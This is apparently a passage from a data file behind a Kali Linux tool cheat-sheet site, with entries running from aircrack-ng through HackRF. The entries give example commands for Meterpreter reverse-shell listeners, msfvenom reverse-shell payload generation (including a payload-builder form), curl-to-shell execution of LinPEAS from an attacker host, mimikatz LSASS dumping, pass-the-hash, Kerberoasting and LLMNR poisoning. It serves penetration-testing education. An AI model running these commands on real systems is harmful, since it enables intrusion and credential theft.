    risk: 'low',
    interface: 'CLI',
    mitre: 'T1589 — Gather Victim Identity Information',
    syntax: 'cewl -d <depth> -m <min_len> -w <output> <url>',
    flags: [
      { flag: '-d <n>', desc: 'Spider depth (default 2)' },
      { flag: '-m <n>', desc: 'Minimum word length' },
      { flag: '-e', desc: 'Also collect email addresses' },
      { flag: '-w <file>', desc: 'Write wordlist to file' },
    ],
    examples: [
      {
        title: 'Build Company-Specific Wordlist',
        cmd: 'cewl -d 3 -m 6 -w target_words.txt https://targetcorp.com',
        note: 'Combine with John/Hashcat rules for high-success password attacks.',
      },
    ],
  },

  // ================= 06. WIRELESS ATTACKS =================
  {
    id: 'aircrack-ng',
    name: 'Aircrack-ng Suite',
    category: 'wireless-attacks',
    package: 'aircrack-ng',
    tagline: 'Complete 802.11 Wi-Fi auditing, capture & cracking suite',
    description:
      'Includes airmon-ng (monitor mode), airodump-ng (packet capture), aireplay-ng (deauth/injection), and aircrack-ng (WPA2/WEP cracking).',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'aircrack-ng -w <wordlist> -b <bssid> <capture.cap>',
    flags: [
      { flag: 'airmon-ng start wlan0', desc: 'Enable monitor mode on wireless adapter' },
      { flag: 'airodump-ng wlan0mon', desc: 'Scan nearby APs and connected clients' },
      { flag: 'aireplay-ng --deauth 5 -a <BSSID> wlan0mon', desc: 'Force client reconnect to capture 4-way handshake' },
      { flag: 'aircrack-ng -w rockyou.txt cap-01.cap', desc: 'Crack captured WPA/WPA2 handshake' },
    ],
    examples: [
      {
        title: 'Targeted Handshake Capture & Crack',
        cmd: 'sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon',
        note: 'Requires a wireless card supporting monitor mode and packet injection.',
      },
    ],
  },
  {
    id: 'wifite',
    name: 'Wifite2',
    category: 'wireless-attacks',
    package: 'wifite',
    tagline: 'Automated wireless auditing script for WEP, WPA, and WPS',
    description:
      'Automates monitor mode setup, target selection, PMKID capture, Pixie-Dust WPS attacks, and handshake cracking.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'sudo wifite [options]',
    flags: [
      { flag: '--kill', desc: 'Kill conflicting NetworkManager processes' },
      { flag: '--pmkid', desc: 'Focus on clientless PMKID capture' },
      { flag: '--dict <file>', desc: 'Wordlist for WPA cracking' },
    ],
    examples: [
      {
        title: 'Automated WPA/PMKID Audit',
        cmd: 'sudo wifite --kill --dict /usr/share/wordlists/rockyou.txt',
        note: 'Presents an interactive numbered list of nearby targets.',
      },
    ],
  },
  {
    id: 'kismet',
    name: 'Kismet',
    category: 'wireless-attacks',
    package: 'kismet',
    tagline: 'Passive 802.11, Bluetooth, and SDR wireless detector & sniffer',
    description:
      'Detects hidden SSIDs, rogue access points, Bluetooth devices, and RF sensors passively without sending probe frames.',
    risk: 'low',
    interface: 'Web UI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'kismet -c <interface>',
    flags: [
      { flag: '-c <iface>', desc: 'Capture source interface' },
      { flag: 'Web UI', desc: 'Served at http://localhost:2501' },
    ],
    examples: [
      {
        title: 'Start Passive Wi-Fi & BT Monitoring',
        cmd: 'sudo kismet -c wlan0',
        note: 'Open http://127.0.0.1:2501 to view live device telemetry.',
      },
    ],
  },
  {
    id: 'bettercap',
    name: 'Bettercap',
    category: 'wireless-attacks',
    package: 'bettercap',
    tagline: 'Swiss-army knife for Wi-Fi, BLE, and Ethernet MITM attacks',
    description:
      'Modular Go framework for ARP spoofing, DNS spoofing, Wi-Fi deauth/PMKID, BLE enumeration, and live HTTP/HTTPS sniffing.',
    risk: 'critical',
    interface: 'CLI / Web UI',
    mitre: 'T1557 — Adversary-in-the-Middle',
    syntax: 'sudo bettercap -iface <iface>',
    flags: [
      { flag: '-iface <dev>', desc: 'Network interface to bind' },
      { flag: '-caplet <name>', desc: 'Load automation caplet (e.g., http-ui)' },
      { flag: 'net.probe on', desc: 'Discover active hosts on LAN' },
    ],
    examples: [
      {
        title: 'Launch Bettercap with Web UI',
        cmd: 'sudo bettercap -iface eth0 -caplet http-ui',
        note: 'Provides a real-time browser dashboard for LAN & Wi-Fi modules.',
      },
    ],
  },

  // ================= 07. REVERSE ENGINEERING =================
  {
    id: 'ghidra',
    name: 'Ghidra',
    category: 'reverse-engineering',
    package: 'ghidra',
    tagline: 'NSA’s open-source software reverse engineering & decompiler suite',
    description:
      'Disassembles and decompiles x86, ARM, MIPS, and PowerPC binaries into readable C-like pseudocode with collaborative project support.',
    risk: 'low',
    interface: 'GUI',
    mitre: 'T1027 — Obfuscated Files or Information',
    syntax: 'ghidra',
    flags: [
      { flag: 'Decompiler', desc: 'Converts assembly functions to C pseudocode' },
      { flag: 'Symbol Tree', desc: 'Inspect imports, exports, and functions' },
    ],
    examples: [
      {
        title: 'Launch Ghidra SRE',
        cmd: 'ghidra &',
        note: 'Ideal for malware triage, firmware analysis, and binary exploitation.',
      },
    ],
  },
  {
    id: 'radare2',
    name: 'Radare2',
    category: 'reverse-engineering',
    package: 'radare2',
    tagline: 'Scriptable CLI disassembler, debugger & binary patcher',
    description:
      'Lightweight unix-like reverse engineering framework with visual graph mode, binary diffing, and ROP gadget searching.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1027 — Obfuscated Files or Information',
    syntax: 'r2 [options] <binary>',
    flags: [
      { flag: '-A', desc: 'Run auto-analysis (aaa) on load' },
      { flag: '-w', desc: 'Open binary in write mode for patching' },
      { flag: 'VV', desc: 'Enter visual ASCII control-flow graph mode' },
    ],
    examples: [
      {
        title: 'Analyze ELF Binary',
        cmd: 'r2 -A ./challenge_bin',
        note: 'Inside r2, run `afl` to list functions and `pdf @ main` to disassemble main.',
      },
    ],
  },
  {
    id: 'gdb',
    name: 'GDB (with PEDA/pwndbg)',
    category: 'reverse-engineering',
    package: 'gdb',
    tagline: 'GNU Debugger for dynamic binary analysis & exploit dev',
    description:
      'Inspects registers, stack frames, heap chunks, and memory mappings at runtime to develop buffer overflow and ROP exploits.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1203 — Exploitation for Client Execution',
    syntax: 'gdb -q <binary>',
    flags: [
      { flag: '-q', desc: 'Quiet mode (suppress startup banner)' },
      { flag: 'b *main', desc: 'Set breakpoint at main' },
      { flag: 'x/20gx $rsp', desc: 'Examine 20 quadwords at stack pointer' },
    ],
    examples: [
      {
        title: 'Debug Binary & Check Protections',
        cmd: 'gdb -q ./vuln_app',
        note: 'Pair with `checksec` to inspect NX, ASLR, PIE, and Canary flags.',
      },
    ],
  },
  {
    id: 'jadx',
    name: 'JADX',
    category: 'reverse-engineering',
    package: 'jadx',
    tagline: 'Dex-to-Java decompiler for Android APK analysis',
    description:
      'Decompiles Android Dalvik bytecode (.dex/.apk) into clean Java source code and decoded AndroidManifest.xml resources.',
    risk: 'low',
    interface: 'CLI / GUI',
    mitre: 'T1406 — Obfuscated Files or Information (Mobile)',
    syntax: 'jadx-gui <app.apk>',
    flags: [
      { flag: '-d <dir>', desc: 'Output directory for decompiled Java files' },
      { flag: 'jadx-gui', desc: 'Launch interactive GUI with cross-references' },
    ],
    examples: [
      {
        title: 'Decompile Android APK',
        cmd: 'jadx -d ./out_src target_app.apk',
        note: 'Search decompiled code for hardcoded API keys and endpoints.',
      },
    ],
  },
  {
    id: 'apktool',
    name: 'Apktool',
    category: 'reverse-engineering',
    package: 'apktool',
    tagline: 'Decode, modify, and rebuild Android APK smali & resources',
    description:
      'Unpacks Android APKs into smali bytecode and readable XML, enabling SSL pinning bypasses and repackaging.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1575 — Native Code (Mobile)',
    syntax: 'apktool d <app.apk>',
    flags: [
      { flag: 'd <apk>', desc: 'Decode APK to smali and resources' },
      { flag: 'b <dir>', desc: 'Rebuild modified directory into APK' },
    ],
    examples: [
      {
        title: 'Unpack APK for Smali Inspection',
        cmd: 'apktool d app-release.apk -o unpacked_app',
        note: 'Re-sign rebuilt APKs with `apksigner` before installing.',
      },
    ],
  },

  // ================= 08. EXPLOITATION TOOLS =================
  {
    id: 'metasploit',
    name: 'Metasploit Framework',
    category: 'exploitation-tools',
    package: 'metasploit-framework',
    tagline: 'Modular penetration testing & exploit execution platform',
    description:
      'Houses thousands of verified exploits, auxiliary scanners, post-exploitation modules, and Meterpreter in-memory payloads.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1203 — Exploitation for Client Execution',
    syntax: 'msfconsole [options]',
    flags: [
      { flag: '-q', desc: 'Quiet start without ASCII banner' },
      { flag: '-x "<cmds>"', desc: 'Execute console commands on startup' },
      { flag: 'search <cve>', desc: 'Search exploits and auxiliary modules' },
      { flag: 'use exploit/multi/handler', desc: 'Start reverse shell listener' },
    ],
    examples: [
      {
        title: 'One-Liner Multi/Handler Listener',
        cmd: 'msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST tun0; set LPORT 4444; run"',
        note: 'Listens for incoming Meterpreter reverse connections.',
      },
    ],
  },
  {
    id: 'msfvenom',
    name: 'MSFVenom',
    category: 'exploitation-tools',
    package: 'metasploit-framework',
    tagline: 'Standalone Metasploit payload & shellcode generator',
    description:
      'Generates staged and stageless payloads for Windows (.exe, .dll), Linux (.elf), Web (.php, .jsp, .war), Android (.apk), and raw shellcode.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1587.001 — Develop Capabilities: Malware',
    syntax: 'msfvenom -p <payload> LHOST=<ip> LPORT=<port> -f <format> -o <out>',
    flags: [
      { flag: '-p <payload>', desc: 'Payload (e.g., windows/x64/meterpreter/reverse_tcp)' },
      { flag: '-f <format>', desc: 'Output format (exe, elf, raw, c, python, war)' },
      { flag: '-b <chars>', desc: 'Bad characters to avoid in shellcode (e.g., "\\x00")' },
      { flag: '-e <encoder>', desc: 'Encoder (e.g., x86/shikata_ga_nai)' },
      { flag: '-o <file>', desc: 'Output file path' },
    ],
    examples: [
      {
        title: 'Stageless Linux ELF Reverse Shell',
        cmd: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f elf -o shell.elf',
        note: 'Compatible with standard `nc -lvnp 4444` listener.',
      },
    ],
    builder: {
      baseCmd: 'msfvenom',
      sudo: false,
      targetLabel: 'LHOST (Your IP)',
      targetPlaceholder: '10.10.14.2',
      targetFlag: 'LHOST=',
      noSpaceTargetFlag: true,
      options: [
        {
          id: 'payload',
          label: 'Payload (-p)',
          type: 'select',
          choices: [
            { label: 'Linux x64 Reverse Shell', value: '-p linux/x64/shell_reverse_tcp' },
            { label: 'Windows x64 Meterpreter', value: '-p windows/x64/meterpreter/reverse_tcp' },
            { label: 'PHP Meterpreter', value: '-p php/meterpreter_reverse_tcp' },
            { label: 'Java WAR Reverse Shell', value: '-p java/jsp_shell_reverse_tcp' },
          ],
          defaultValue: '-p linux/x64/shell_reverse_tcp',
        },
        { id: 'lport', label: 'LPORT', type: 'text', flagPrefix: 'LPORT=', placeholder: '4444' },
        {
          id: 'format',
          label: 'Format (-f)',
          type: 'select',
          choices: [
            { label: 'elf (Linux)', value: '-f elf' },
            { label: 'exe (Windows)', value: '-f exe' },
            { label: 'raw (PHP/Script)', value: '-f raw' },
            { label: 'war (Tomcat)', value: '-f war' },
            { label: 'python', value: '-f python' },
          ],
          defaultValue: '-f elf',
        },
        { id: 'output', label: 'Output File (-o)', type: 'text', flagPrefix: '-o ', placeholder: 'payload.elf' },
      ],
    },
  },
  {
    id: 'crackmapexec',
    name: 'NetExec / CrackMapExec',
    category: 'exploitation-tools',
    package: 'netexec',
    tagline: 'Swiss-army knife for Active Directory & SMB/WinRM pentesting',
    description:
      'Automates password spraying, pass-the-hash, SAM/LSA dumping, BloodHound collection, and command execution across Windows networks.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1021.002 — SMB/Windows Admin Shares',
    syntax: 'nxc smb <target_cidr> -u <user> -p <pass> [options]',
    flags: [
      { flag: 'smb / winrm / ldap', desc: 'Target protocol module' },
      { flag: '-H <NTLM>', desc: 'Authenticate via Pass-the-Hash' },
      { flag: '--sam / --lsa', desc: 'Dump local SAM hashes or LSA secrets' },
      { flag: '--shares', desc: 'Enumerate accessible SMB shares' },
    ],
    examples: [
      {
        title: 'Spray Credentials & Check Admin Access',
        cmd: 'nxc smb 10.10.14.0/24 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c --shares',
        note: '(Pwn3d!) indicates local administrator privileges on the host.',
      },
    ],
  },
  {
    id: 'impacket',
    name: 'Impacket Suite',
    category: 'exploitation-tools',
    package: 'python3-impacket',
    tagline: 'Python classes for low-level SMB, MSRPC, and Kerberos attacks',
    description:
      'Essential Active Directory toolkit including secretsdump.py, psexec.py, wmiexec.py, GetUserSPNs.py (Kerberoasting), and ntlmrelayx.py.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1558.003 — Kerberoasting',
    syntax: 'impacket-secretsdump <domain>/<user>:<pass>@<ip>',
    flags: [
      { flag: 'impacket-GetUserSPNs', desc: 'Request TGS tickets for Kerberoasting' },
      { flag: 'impacket-secretsdump', desc: 'DCSync / SAM / NTDS.dit hash extraction' },
      { flag: 'impacket-wmiexec', desc: 'Semi-interactive shell over WMI' },
      { flag: 'impacket-ntlmrelayx', desc: 'Relay captured NTLM auth to targets' },
    ],
    examples: [
      {
        title: 'Kerberoasting Service Accounts',
        cmd: 'impacket-GetUserSPNs corp.local/jsmith:Pass123 -dc-ip 10.10.14.10 -request -outputfile tgs.hashes',
        note: 'Crack extracted TGS hashes offline using Hashcat mode 13100.',
      },
    ],
  },
  {
    id: 'beef-xss',
    name: 'BeEF (Browser Exploitation Framework)',
    category: 'exploitation-tools',
    package: 'beef-xss',
    tagline: 'Client-side browser hooking & XSS post-exploitation framework',
    description:
      'Demonstrates the real-world impact of Cross-Site Scripting by hooking victim browsers and executing social engineering or network-recon modules.',
    risk: 'critical',
    interface: 'Web UI',
    mitre: 'T1189 — Drive-by Compromise',
    syntax: 'sudo beef-xss',
    flags: [
      { flag: 'Web UI', desc: 'Admin panel at http://127.0.0.1:3000/ui/panel' },
      { flag: 'hook.js', desc: 'Injected JS hook served on port 3000' },
    ],
    examples: [
      {
        title: 'Start BeEF Server',
        cmd: 'sudo beef-xss',
        note: 'Default credentials must be changed on first launch.',
      },
    ],
  },

  // ================= 09. SNIFFING & SPOOFING =================
  {
    id: 'wireshark',
    name: 'Wireshark',
    category: 'sniffing-spoofing',
    package: 'wireshark',
    tagline: 'Deep packet inspection & network protocol analyzer',
    description:
      'Captures and dissects hundreds of network protocols with powerful display filters, TCP stream reconstruction, and object extraction.',
    risk: 'low',
    interface: 'GUI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'wireshark [capture.pcap]',
    flags: [
      { flag: 'http.request.method == POST', desc: 'Display filter for HTTP POSTs' },
      { flag: 'ip.addr == 10.10.14.55', desc: 'Filter traffic to/from specific IP' },
      { flag: 'tcp.flags.syn == 1 && tcp.flags.ack == 0', desc: 'Spot SYN port scans' },
    ],
    examples: [
      {
        title: 'Inspect Saved PCAP Capture',
        cmd: 'wireshark capture.pcap &',
        note: 'Right-click any packet -> Follow -> TCP Stream to read cleartext sessions.',
      },
    ],
  },
  {
    id: 'tshark',
    name: 'TShark',
    category: 'sniffing-spoofing',
    package: 'tshark',
    tagline: 'Terminal-based Wireshark for headless packet capture & parsing',
    description:
      'Brings Wireshark’s full protocol dissectors to the CLI for automated extraction of credentials, DNS queries, and HTTP objects.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'tshark -i <iface> [options]',
    flags: [
      { flag: '-i <iface>', desc: 'Interface to capture on (e.g., eth0, tun0)' },
      { flag: '-r <pcap>', desc: 'Read from existing PCAP file' },
      { flag: '-Y "<filter>"', desc: 'Wireshark display filter' },
      { flag: '-T fields -e <field>', desc: 'Extract specific protocol fields' },
    ],
    examples: [
      {
        title: 'Extract All DNS Queries from PCAP',
        cmd: 'tshark -r traffic.pcap -Y "dns.flags.response == 0" -T fields -e dns.qry.name',
        note: 'Great for spotting DNS exfiltration or C2 beaconing.',
      },
    ],
  },
  {
    id: 'tcpdump',
    name: 'tcpdump',
    category: 'sniffing-spoofing',
    package: 'tcpdump',
    tagline: 'Lightweight universal CLI packet sniffer',
    description:
      'Available on nearly every Linux/Unix host; captures raw packets using BPF filters for later analysis in Wireshark.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1040 — Network Sniffing',
    syntax: 'sudo tcpdump -i <iface> [BPF filter]',
    flags: [
      { flag: '-i <iface>', desc: 'Network interface (or `any`)' },
      { flag: '-nn', desc: 'Disable DNS and port name resolution' },
      { flag: '-w <file.pcap>', desc: 'Write raw packets to PCAP file' },
      { flag: '-A', desc: 'Print packet payload in ASCII' },
    ],
    examples: [
      {
        title: 'Capture ICMP / Ping to Verify Connectivity',
        cmd: 'sudo tcpdump -i tun0 icmp -nn',
        note: 'Confirms blind RCE ping callbacks back to your Kali machine.',
      },
    ],
  },
  {
    id: 'responder',
    name: 'Responder',
    category: 'sniffing-spoofing',
    package: 'responder',
    tagline: 'LLMNR, NBT-NS & mDNS poisoner for Net-NTLMv2 capture',
    description:
      'Listens for broadcast name resolution queries on Windows LANs and responds with rogue SMB/HTTP servers to capture Net-NTLMv2 hashes.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1557.001 — LLMNR/NBT-NS Poisoning',
    syntax: 'sudo responder -I <iface> [options]',
    flags: [
      { flag: '-I <iface>', desc: 'Network interface to listen on' },
      { flag: '-A', desc: 'Analyze mode (passive: observe without poisoning)' },
      { flag: '-w', desc: 'Start WPAD rogue proxy server' },
      { flag: '-v', desc: 'Verbose output' },
    ],
    examples: [
      {
        title: 'Active Poisoning on Internal LAN',
        cmd: 'sudo responder -I eth0 -wd',
        note: 'Captured hashes are saved in /usr/share/responder/logs/.',
      },
    ],
  },

  // ================= 10. POST EXPLOITATION =================
  {
    id: 'linpeas',
    name: 'LinPEAS / WinPEAS',
    category: 'post-exploitation',
    package: 'peass',
    tagline: 'Automated Linux & Windows privilege escalation enumeration',
    description:
      'Scans compromised hosts for SUID binaries, sudo misconfigurations, writable cron jobs, unquoted service paths, and cleartext credentials.',
    risk: 'medium',
    interface: 'CLI',
    mitre: 'T1082 — System Information Discovery',
    syntax: 'curl -L http://<kali_ip>/linpeas.sh | sh',
    flags: [
      { flag: '-a', desc: 'All checks (thorough, slightly slower)' },
      { flag: '-q', desc: 'Quiet mode without banner' },
    ],
    examples: [
      {
        title: 'Serve & Execute LinPEAS In-Memory',
        cmd: 'python3 -m http.server 8000 # on Kali; curl http://10.10.14.2:8000/linpeas.sh | sh',
        note: 'Red/Yellow highlights indicate high-probability privesc vectors.',
      },
    ],
  },
  {
    id: 'bloodhound',
    name: 'BloodHound',
    category: 'post-exploitation',
    package: 'bloodhound',
    tagline: 'Active Directory attack path graph visualizer (Neo4j)',
    description:
      'Maps hidden privilege relationships, ACLs, GPOs, Kerberos delegations, and shortest paths to Domain Admin in Active Directory.',
    risk: 'medium',
    interface: 'GUI',
    mitre: 'T1087.002 — Domain Account Discovery',
    syntax: 'bloodhound-python -u <user> -p <pass> -d <domain> -c All',
    flags: [
      { flag: '-c All', desc: 'Collect all AD objects, sessions, ACLs, and trusts' },
      { flag: '-ns <dc_ip>', desc: 'Specify Domain Controller DNS server' },
      { flag: '--zip', desc: 'Compress output JSONs for BloodHound UI import' },
    ],
    examples: [
      {
        title: 'Remote AD Graph Collection',
        cmd: 'bloodhound-python -d corp.local -u jsmith -p Pass123 -ns 10.10.14.10 -c All --zip',
        note: 'Drag and drop the resulting ZIP into the BloodHound Neo4j UI.',
      },
    ],
  },
  {
    id: 'chisel',
    name: 'Chisel',
    category: 'post-exploitation',
    package: 'chisel',
    tagline: 'Fast TCP/UDP SOCKS5 tunnel over HTTP/WebSockets',
    description:
      'Single static binary used to pivot into internal subnets through a compromised bastion host via reverse SOCKS5 proxies.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1572 — Protocol Tunneling',
    syntax: 'chisel server -p 8080 --reverse',
    flags: [
      { flag: 'server --reverse', desc: 'Run on Kali to accept reverse tunnels' },
      { flag: 'client <ip:port> R:socks', desc: 'Run on target to open SOCKS5 proxy on Kali:1080' },
    ],
    examples: [
      {
        title: 'Reverse SOCKS5 Pivot',
        cmd: './chisel server -p 8001 --reverse # Kali; ./chisel client 10.10.14.2:8001 R:socks # Target',
        note: 'Pair with `proxychains nmap -sT` to scan internal networks.',
      },
    ],
  },
  {
    id: 'mimikatz',
    name: 'Mimikatz',
    category: 'post-exploitation',
    package: 'mimikatz',
    tagline: 'Windows credential, LSASS, Kerberos & Golden Ticket tool',
    description:
      'Extracts plaintext passwords, NTLM hashes, PINs, and Kerberos tickets from Windows memory (LSASS) and forges Golden/Silver tickets.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1003.001 — LSASS Memory',
    syntax: 'mimikatz # privilege::debug; sekurlsa::logonpasswords',
    flags: [
      { flag: 'privilege::debug', desc: 'Enable SeDebugPrivilege (requires Admin)' },
      { flag: 'sekurlsa::logonpasswords', desc: 'Dump active session NTLM/Kerberos creds' },
      { flag: 'lsadump::dcsync', desc: 'Replicate AD user hash via DCSync' },
    ],
    examples: [
      {
        title: 'Dump LSASS Logon Passwords',
        cmd: 'mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"',
        note: 'Kali stores Windows binaries at /usr/share/windows-resources/mimikatz/.',
      },
    ],
  },

  // ================= 11. FORENSICS =================
  {
    id: 'volatility3',
    name: 'Volatility 3',
    category: 'forensics',
    package: 'volatility3',
    tagline: 'Advanced RAM memory forensics & malware analysis framework',
    description:
      'Analyzes raw memory dumps (.raw, .vmem, .dmp) to reconstruct running processes, network sockets, injected DLLs, and registry hives.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1005 — Data from Local System',
    syntax: 'vol -f <memory.dmp> <plugin>',
    flags: [
      { flag: 'windows.pslist / pstree', desc: 'List active processes and parent-child tree' },
      { flag: 'windows.netscan', desc: 'Recover active and closed network connections' },
      { flag: 'windows.malfind', desc: 'Detect injected or suspicious memory regions' },
      { flag: 'windows.cmdline', desc: 'Show command-line arguments of processes' },
    ],
    examples: [
      {
        title: 'Triage Windows Memory Image',
        cmd: 'vol -f memdump.raw windows.pstree',
        note: 'Volatility 3 auto-detects OS symbols without needing --profile.',
      },
    ],
  },
  {
    id: 'binwalk',
    name: 'Binwalk',
    category: 'forensics',
    package: 'binwalk',
    tagline: 'Firmware analysis, signature scanner & file extractor',
    description:
      'Scans binary images and IoT firmware for embedded filesystems (SquashFS, JFFS2), compressed archives, and hidden payloads.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1027 — Obfuscated Files or Information',
    syntax: 'binwalk [options] <file>',
    flags: [
      { flag: '-e', desc: 'Automatically extract known file types' },
      { flag: '-M', desc: 'Matryoshka: recursively scan extracted files' },
      { flag: '-E', desc: 'Compute entropy to spot encrypted/compressed blocks' },
    ],
    examples: [
      {
        title: 'Extract IoT Router Firmware',
        cmd: 'binwalk -eM router_firmware.bin',
        note: 'Extracts SquashFS root filesystem for credential & binary review.',
      },
    ],
  },
  {
    id: 'exiftool',
    name: 'ExifTool',
    category: 'forensics',
    package: 'libimage-exiftool-perl',
    tagline: 'Read, write, and strip metadata across media & PDF files',
    description:
      'Extracts GPS coordinates, camera serials, author usernames, software versions, and hidden comments from images, PDFs, and Office docs.',
    risk: 'low',
    interface: 'CLI',
    mitre: 'T1592 — Gather Victim Host Information',
    syntax: 'exiftool <file>',
    flags: [
      { flag: '-all=', desc: 'Strip all metadata from file (OPSEC sanitization)' },
      { flag: '-r <dir>', desc: 'Recursively inspect directory' },
    ],
    examples: [
      {
        title: 'Inspect Document Author & Software',
        cmd: 'exiftool leaked_report.pdf',
        note: 'Often reveals internal Windows usernames and PDF generator versions.',
      },
    ],
  },
  {
    id: 'autopsy',
    name: 'Autopsy',
    category: 'forensics',
    package: 'autopsy',
    tagline: 'Graphical digital forensics platform for disk & mobile images',
    description:
      'Sleuth Kit-powered GUI for timeline analysis, deleted file recovery, keyword indexing, browser artifact parsing, and hash matching.',
    risk: 'low',
    interface: 'GUI',
    mitre: 'T1005 — Data from Local System',
    syntax: 'autopsy',
    flags: [
      { flag: 'Ingest Modules', desc: 'Automated EXIF, browser history, and YARA scanning' },
    ],
    examples: [
      {
        title: 'Launch Autopsy Case Manager',
        cmd: 'autopsy &',
        note: 'Supports E01, DD/RAW, VMDK, and logical file sets.',
      },
    ],
  },

  // ================= 12. REPORTING TOOLS =================
  {
    id: 'cherrytree',
    name: 'CherryTree',
    category: 'reporting-tools',
    package: 'cherrytree',
    tagline: 'Hierarchical note-taking & pentest evidence organizer',
    description:
      'Structured rich-text & syntax-highlighted notebook ideal for organizing host enumeration, screenshots, and credentials during engagements.',
    risk: 'low',
    interface: 'GUI',
    mitre: 'Documentation & Evidence',
    syntax: 'cherrytree [notes.ctb]',
    flags: [
      { flag: '.ctb / .ctz', desc: 'SQLite or password-encrypted archive format' },
    ],
    examples: [
      {
        title: 'Open Engagement Notebook',
        cmd: 'cherrytree engagement_notes.ctb &',
        note: 'Supports exporting entire node trees to HTML or PDF.',
      },
    ],
  },
  {
    id: 'dradis',
    name: 'Dradis Framework',
    category: 'reporting-tools',
    package: 'dradis',
    tagline: 'Collaborative pentest reporting & vulnerability aggregator',
    description:
      'Imports Nmap, Nessus, Burp, and Nikto outputs into a shared web workspace and exports branded Word/HTML/PDF client reports.',
    risk: 'low',
    interface: 'Web UI',
    mitre: 'Documentation & Evidence',
    syntax: 'sudo dradis',
    flags: [
      { flag: 'Web UI', desc: 'Runs at https://127.0.0.1:3000' },
    ],
    examples: [
      {
        title: 'Start Dradis Reporting Server',
        cmd: 'sudo service dradis start',
        note: 'Streamlines multi-tester report consolidation.',
      },
    ],
  },

  // ================= 13. SOCIAL ENGINEERING =================
  {
    id: 'setoolkit',
    name: 'Social-Engineer Toolkit (SET)',
    category: 'social-engineering',
    package: 'set',
    tagline: 'Open-source penetration testing framework for social engineering',
    description:
      'Provides authorized phishing templates, website credential cloners, Spear-Phishing vectors, and QRCode generators for awareness testing.',
    risk: 'critical',
    interface: 'CLI',
    mitre: 'T1566 — Phishing',
    syntax: 'sudo setoolkit',
    flags: [
      { flag: '1) Social-Engineering Attacks', desc: 'Main attack menu' },
      { flag: '2) Website Attack Vectors', desc: 'Credential Harvester / Site Cloner' },
    ],
    examples: [
      {
        title: 'Launch Interactive SET Console',
        cmd: 'sudo setoolkit',
        note: 'Use strictly within authorized security awareness engagements.',
      },
    ],
  },
  {
    id: 'gophish',
    name: 'Gophish',
    category: 'social-engineering',
    package: 'gophish',
    tagline: 'Open-source phishing simulation & metrics platform',
    description:
      'Tracks email opens, link clicks, and credential submissions across scheduled security awareness campaigns with a clean admin dashboard.',
    risk: 'high',
    interface: 'Web UI',
    mitre: 'T1566.002 — Spearphishing Link',
    syntax: 'gophish',
    flags: [
      { flag: 'Admin UI', desc: 'https://127.0.0.1:3333' },
      { flag: 'Phishing Listener', desc: 'Port 80/443 configured in config.json' },
    ],
    examples: [
      {
        title: 'Start Gophish Campaign Server',
        cmd: 'sudo ./gophish',
        note: 'Initial admin password is printed to stdout on first run.',
      },
    ],
  },

  // ================= 14. HARDWARE & SDR =================
  {
    id: 'gqrx',
    name: 'Gqrx SDR',
    category: 'hardware-sdr',
    package: 'gqrx-sdr',
    tagline: 'Software-defined radio receiver & spectrum waterfall',
    description:
      'Visualizes RF spectrum from RTL-SDR, HackRF, and BladeRF hardware to inspect ISM bands (315/433/868 MHz), keyfobs, and IoT telemetry.',
    risk: 'low',
    interface: 'GUI',
    mitre: 'RF / Hardware Recon',
    syntax: 'gqrx',
    flags: [
      { flag: 'FFT Waterfall', desc: 'Real-time RF signal visualization' },
      { flag: 'AM/FM/NFM', desc: 'Live demodulation modes' },
    ],
    examples: [
      {
        title: 'Launch Gqrx Spectrum Analyzer',
        cmd: 'gqrx &',
        note: 'Pair with RTL-SDR v3 or HackRF One.',
      },
    ],
  },
  {
    id: 'proxmark3',
    name: 'Proxmark3',
    category: 'hardware-sdr',
    package: 'proxmark3',
    tagline: 'RFID & NFC security research, cloning, and sniffing tool',
    description:
      'Reads, cracks, and emulates LF (125 kHz HID/EM410x) and HF (13.56 MHz MIFARE Classic/DESFire) access badges.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'T1200 — Hardware Additions',
    syntax: 'pm3',
    flags: [
      { flag: 'lf search', desc: 'Auto-detect Low Frequency RFID card' },
      { flag: 'hf search', desc: 'Auto-detect High Frequency NFC card' },
      { flag: 'hf mf autopwn', desc: 'Automated MIFARE Classic key recovery' },
    ],
    examples: [
      {
        title: 'Connect to Proxmark3 Hardware',
        cmd: 'pm3',
        note: 'Run `hw tune` first to verify antenna coupling.',
      },
    ],
  },
  {
    id: 'hackrf',
    name: 'HackRF Tools',
    category: 'hardware-sdr',
    package: 'hackrf',
    tagline: '1 MHz to 6 GHz half-duplex SDR transmit & capture CLI',
    description:
      'Captures raw I/Q RF signals (`hackrf_transfer`) and sweeps wide spectrum bands (`hackrf_sweep`) for wireless hardware testing.',
    risk: 'high',
    interface: 'CLI',
    mitre: 'RF / Hardware Recon',
    syntax: 'hackrf_transfer -r <iq_file> -f <freq_hz> -s <sample_rate>',
    flags: [
      { flag: '-r <file>', desc: 'Receive I/Q samples to file' },
      { flag: '-f <Hz>', desc: 'Center frequency in Hz (e.g., 433920000)' },
      { flag: '-s <Hz>', desc: 'Sample rate (e.g., 2000000 for 2 MSPS)' },
    ],
    examples: [
      {
